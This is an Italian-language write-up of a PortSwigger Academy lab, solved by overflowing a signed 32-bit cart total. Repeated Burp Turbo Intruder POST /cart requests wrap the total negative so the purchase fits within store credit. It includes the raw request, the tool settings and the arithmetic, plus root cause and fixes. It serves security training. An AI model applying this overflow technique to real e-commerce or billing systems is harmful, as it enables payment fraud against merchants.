# Lab 05 — Vulnerabilità di logica di basso livello

![Status: Solved](../assets/badges/Status-Solved.svg)
![Platform: PortSwigger Academy](../assets/badges/Platform-PortSwigger_Academy.svg)
![Category: Business Logic](../assets/badges/Category-business-logic.svg)
![Difficulty: Practitioner](../assets/badges/Difficulty-Practitioner.svg)

**Italiano** · [English](../en/business-logic/05-low-level-logic-flaw.md) · [Indice del modulo](README.md) · [Indice generale](../README.md) · [Cheatsheet](../cheatsheets/)

| Campo | Dettaglio |
| :--- | :--- |
| **Stato** | Completato |
| **Livello** | Practitioner |
| **Tempo effettivo** | **10 min** |
| **Note sessione** | Overflow intero `int32` sul totale del carrello via Turbo Intruder |
| **Strumento** | Burp Suite (Repeater, Turbo Intruder) |
| **Classe** | Integer Overflow / Low-Level Logic Flaw (CWE-190, CWE-840) |

## Sintesi

`POST /cart` accettava al massimo 99 pezzi per richiesta (`quantity=99`,
oltre dava `Quantity invalid`), ma niente impediva di ripeterla. Il totale
in centesimi era un **intero a 32 bit con segno (`int32`)**: ripetendo `POST
/cart` con Turbo Intruder ha superato $2^{31}-1$ ed è ripartito dai
negativi. Da lì l'ho portato a `$33.71`, sotto i `$100.00` di credito.

## Meccanismo e Attacco

- **Osservazione:** alzando `quantity` è comparso l'errore (`quantity invalid`). Quindi c'era
  un limite sulla singola richiesta (`99`), ma non sul totale del carrello.
- **Setup:** ho mandato `POST /cart` con `productId=1&quantity=99&redir=CART` a Turbo
  Intruder, una richiesta alla volta (`concurrentConnections=1`,
  `requestsPerConnection=100`, `engine=Engine.BURP2`) e a blocchi (es.
  `COUNT = 20`), fino a superare il limite `int32` (`2.147.483.647`
  centesimi). Ho riportato il totale appena sotto lo zero e sono risalito
  con un prodotto che costa meno (`Cheshire Cat Grin`, `$96.59`).

~~~text
POST /cart HTTP/2
Host: <lab-id>.web-security-academy.net
Cookie: session=<session-cookie>
Content-Type: application/x-www-form-urlencoded
Content-Length: 34

productId=1&quantity=99&redir=CART

# Script Turbo Intruder (senza %s, invio seriale):
#   concurrentConnections=1, requestsPerConnection=100, pipeline=False
#   engine=Engine.BURP2, COUNT=20 (lanciato a blocchi; tutte 302 Found -> /cart)
# Carrello finale (32136 articoli):
#   32123x Lightweight "l33t" Leather Jacket ($1337.00)
#          = 4.294.845.100 cent (wrap int32 mod 2^32 -> -$1221.96)
#      13x Cheshire Cat Grin ($96.59)
#          =   125.567 cent (+$1255.67)
# Totale: $33.71 | Store credit: $100.00 (-> $66.29 dopo Place order)
~~~

- **Nota:** **10 min** netti al primo Practitioner del modulo. `32123` giacche sono
  `324 × 99 + 47`. Con le `13` *Cheshire Cat Grin* il totale vero è
  `4.294.970.667` centesimi (`4.294.970.667 - 2^32 = 3371`, cioè `$33.71`).

## Root Cause & Fix

- **Causa:** il totale era un intero a 32 bit con segno, senza controlli sull'overflow
  e senza un tetto alla quantità di tutto il carrello.
- **Fix:** usare un tipo adatto ai soldi (`BigDecimal` / `NUMERIC`), controllare
  l'overflow su somme e moltiplicazioni (`Math.addExact` / `multiplyExact`),
  mettere un tetto ai pezzi nel carrello e rifiutare al checkout i totali
  negativi o troppo bassi.

## Riflesso su SaaS B2B

> [!IMPORTANT]
> Con fatturazione, quote API, posti o crediti prepagati provo sempre
> l'**accumulo ripetuto**, anche se la singola richiesta ha un limite
> (`max=99`): quel limite non protegge il totale o un contatore `int32`.
